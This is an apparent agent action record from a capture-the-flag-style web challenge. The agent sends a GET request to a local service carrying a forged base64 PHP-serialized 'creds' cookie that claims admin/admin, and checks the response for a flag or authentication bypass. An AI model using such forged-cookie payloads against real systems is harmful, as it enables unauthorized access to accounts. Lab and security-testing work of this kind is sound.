# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试有效Cookie重放完成当前任务

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check response for flag or auth bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtzOjU6ImFkbWluIjt9","keyword":"flag","method":"GET","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32827/index.php"},"human_readable_thought":"测试有效Cookie重放完成当前任务","identifier":"cookie_replay_test","next_movements":[{"id":"test_auth_bypass","op":"done"}]}
```

